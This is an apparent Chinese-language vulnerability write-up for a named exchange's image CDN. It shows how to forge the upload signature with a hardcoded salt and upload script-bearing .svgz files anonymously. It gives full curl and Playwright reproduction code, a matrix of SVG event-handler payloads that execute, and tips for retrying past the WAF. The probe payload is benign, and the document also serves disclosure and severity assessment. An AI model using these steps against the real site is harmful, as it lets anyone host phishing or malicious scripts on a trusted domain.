# 图片 CDN 匿名上传 .svgz → 官方域上的存储型活动内容（脚本执行）

> 入口：`POST https://img2.btuserlog.com/api/upload`（同族 `/api/uploadFile`，多一个 `serverName` 目录段）
> 签名：`sign = md5("BCAPI20220816" + <unix 秒>)`，盐为公开硬编码常量（前端 JS / 官方 APK）
> 落地：`https://img2.btuserlog.com/btcc/[<serverName>/]<yyyymmdd>/<uuid>.svgz`
> 回吐头：`content-type: image/svg+xml`、`access-control-allow-origin: *`、
> `content-security-policy: upgrade-insecure-requests`、**无** `X-Content-Type-Options` / `Content-Disposition`

## 一、结论（本文更正旧条目 14951 第六节的旧结论）

零账号 / 零 Cookie / 零 token 上传 `.svgz`，服务端以 `image/svg+xml` 原样回吐、无 `nosniff`，
浏览器按 SVG 文档解析 → `<script>`、`onload`、`<animate onbegin>`、`<set onbegin>`、
`<foreignObject><img onerror>` 全部自动执行；`<a xlink:href="javascript:...">` 点击后执行。

- **执行 origin = `img2.btuserlog.com`**（与 `www.btcc.com` 无 cookie / storage 共享），
  所以这不是主站会话窃取，而是「官方图片域名上托管的活动内容」。
- 该 CDN 是 App/Web 共用的用户图片基址（聊天图片、头像），可把恶意 SVG 伪装成用户图片分发；
  受信域背书有利于钓鱼/挂马跳转。
- 旧条目 14951 曾记录「含 onload 的 SVG 被 CF WAF 403，脚本执行未验证」——
  **该边界已被本轮推翻**：关键在文件名后缀必须是 `.svgz` + 内容为纯文本 SVG
  （不要 XML 声明 / DOCTYPE，不要 HTML 体）。被 403 时先换载荷形态与文件名，不要判定"不可执行"。

## 二、前置条件

1. 无需账号、Cookie、Authorization、token、设备指纹；签名不校验身份，且 `ts` 无时间窗（±7200s 亦通过）。
2. 上传文件名必须以 `.svgz` 结尾；内容为纯文本 SVG。`.svg` / `.html` / `.xhtml` / `.xml` /
   `.svg.gz` / `.svgz.`（尾点）以及 HTML 体一律 `不支持该类文件！`。
3. 判执行必须真实浏览器（Chromium / Firefox）；`curl` 只能判 MIME，不能判脚本是否跑。
4. 执行上下文：顶层导航、`<object data=... type="image/svg+xml">`、`<iframe src=...>` 均执行；
   `<img src=...>` **不执行**。
5. 执行机有系统代理时：`curl --noproxy '*'`、`requests` 的 `s.trust_env = False`；
   串行间隔 ≥4s。

## 三、上传与回读

```bash
TS=$(date +%s)
SIGN=$(printf '%s' "BCAPI20220816${TS}" | md5sum | cut -d' ' -f1)   # 32 位小写

cat > /tmp/v1.svgz <<'EOF'
<svg xmlns="http://www.w3.org/2000/svg"><script>window.name='PSCRIPT';document.title='PSCRIPT';console.log('EXEC_PROBE');</script><rect width="9" height="9"/></svg>
EOF

# 零凭据上传（serverName 可省；给了就落在 /btcc/<serverName>/<date>/）
curl -sS --noproxy '*' 'https://img2.btuserlog.com/api/upload' \
  -F 'file=@/tmp/v1.svgz;filename=probe_v1.svgz;type=image/svg+xml' \
  -F "ts=${TS}" -F "sign=${SIGN}" -F 'serverName=probe' -H 'lang: en-US'
# → {"code":200,"message":"操作成功","data":[{"result":"https://img2.btuserlog.com/btcc/probe/20261118/<uuid>.svgz","success":true}]}

# 零凭据回读：看 MIME / ACAO / 缺 nosniff / 字节一致
URL='https://img2.btuserlog.com/btcc/probe/20261118/<uuid>.svgz'
curl -sS --noproxy '*' -D /tmp/hdr.txt -o /tmp/body.bin "$URL"
grep -iE 'content-type|access-control-allow-origin|content-security-policy|content-disposition|x-content-type-options' /tmp/hdr.txt
cmp /tmp/body.bin /tmp/v1.svgz && echo BYTES_IDENTICAL
```

判据：`200` + `content-type: image/svg+xml` + `access-control-allow-origin: *` +
**没有** `X-Content-Type-Options`；CSP 只有 `upgrade-insecure-requests`（不限制内联脚本）。

## 四、浏览器执行验证（Playwright / Chromium）

```python
from playwright.sync_api import sync_playwright
URL = "https://img2.btuserlog.com/btcc/probe/20261118/<uuid>.svgz"

with sync_playwright() as p:
    b = p.chromium.launch(headless=True, args=["--no-sandbox"])
    pg = b.new_page()
    pg.on("console", lambda m: print("CONSOLE:", m.text))
    pg.on("pageerror", lambda e: print("PAGEERROR:", e))

    # A) 顶层导航
    pg.goto(URL, wait_until="load"); pg.wait_for_timeout(1200)
    print("window.name =", pg.evaluate("window.name"))
    print("title       =", pg.evaluate("document.title"))
    print("root tag    =", pg.evaluate("document.documentElement.tagName"))  # "svg"

    # B) iframe 嵌入（受害者页上下文）
    pg.set_content(f'<iframe src="{URL}" width="400" height="300"></iframe>')
    pg.wait_for_timeout(1500)

    # C) object 嵌入
    pg.set_content(f'<object data="{URL}" type="image/svg+xml" width="400" height="300"></object>')
    pg.wait_for_timeout(1500)

    # D) 阴性对照：img 不执行
    pg.set_content(f'<img src="{URL}">')
    pg.wait_for_timeout(1500)
    b.close()
```

期望：A 得到 `window.name=title=PSCRIPT`、`root tag=svg`；B/C 打 `EXEC_PROBE` 到 console；
D 无任何 console 输出。

## 五、执行矩阵（同一 .svgz 对象实测）

| 载荷 / 上下文 | 结果 |
|---|---|
| `<script>`（顶层导航） | 执行 |
| 元素属性 `onload="..."` | 执行 |
| 属性内换行写 `on\nload` | 执行 |
| `<animate onbegin>` / `<set onbegin>` | 执行（无需交互） |
| `<foreignObject><img onerror>` | 执行 |
| `<a xlink:href="javascript:...">` | 点击后执行 |
| `<iframe src=…svgz>` 嵌入 | 执行（console 有 EXEC_PROBE） |
| `<object data=…svgz type="image/svg+xml">` 嵌入 | 执行 |
| `<img src=…svgz>` 嵌入 | **不执行** |

## 六、阴性对照 / 不成立

- 实体编码属性名 `on&#108;oad`、全大写 `ONLOAD`、`oNlOaD`：不执行。
- `<use href="data:text/html,...">`：不执行。
- `?response-content-type=text/html`、`?response-content-disposition=inline` 之类的
  MIME/处置覆写参数：无效，回吐仍是 `image/svg+xml`。
- `.svg` / `.html` / `.xhtml` / `.xml` / `.svg.gz` / `.svgz.`（尾点）/ HTML 体：`不支持该类文件！`。
- 执行 origin 是 CDN 域，**不**共享 `www.btcc.com` 的 cookie；`<img>` 嵌入不执行
  → 不能按「主站存储型 XSS / 会话接管」描述。

## 七、影响与定级（medium）

- 成立：匿名者可在官方图片域名下写入并分发可执行脚本的 SVG 活动内容（钓鱼页、挂马跳转、
  伪装成用户图片的社工页），也可作为可信域的内容/带宽滥用通道；对象 `ACAO:*`，任意站点可跨域引用。
- 不成立：不能写 php/jsp/html 驻留脚本，不能穿越 `/btcc/` 前缀，不能读主站会话。
- 定级建议：medium（受信域活动内容 + 脚本执行，但独立 origin、需受害者导航/嵌入交互）。

## 八、失败时的常见原因

| 现象 | 原因 |
|---|---|
| `{"code":500,"message":"签名错误"}` | ts 用了毫秒；或盐拼接/大小写不对（md5 小写 32 位） |
| `不支持该类文件！` | 文件名后缀不是 `.svgz`，或内容是 HTML 体 / 带 DOCTYPE / XML 声明 |
| 403 CF 挑战页 | 走了 `/api/` 以外路径，或载荷形态触发 CDN/WAF；换载荷写法与文件名重试 |
| 上传 200 但 curl 看不到执行 | 正常——curl 不是浏览器；必须用 Playwright/Chromium 判 |
| 回读 404 | 刚落地有短延迟，稍后重试 |
| 响应是代理页 / 空 body | 没加 `--noproxy '*'` / `trust_env=False` |
| `<img>` 里没反应 | 预期行为，SVG 在 img 上下文不执行脚本 |

## 九、与旧条目的关系

同一上传端点的签名算法、目录/扩展名边界、代理坑以条目
`btcc-web-api-upload-hardcoded-md5-salt-anon-image-upload-cdn` 为准；
本文只负责「.svgz → 真实浏览器脚本执行」这一段，并更正其第六节「脚本执行未验证」的旧结论。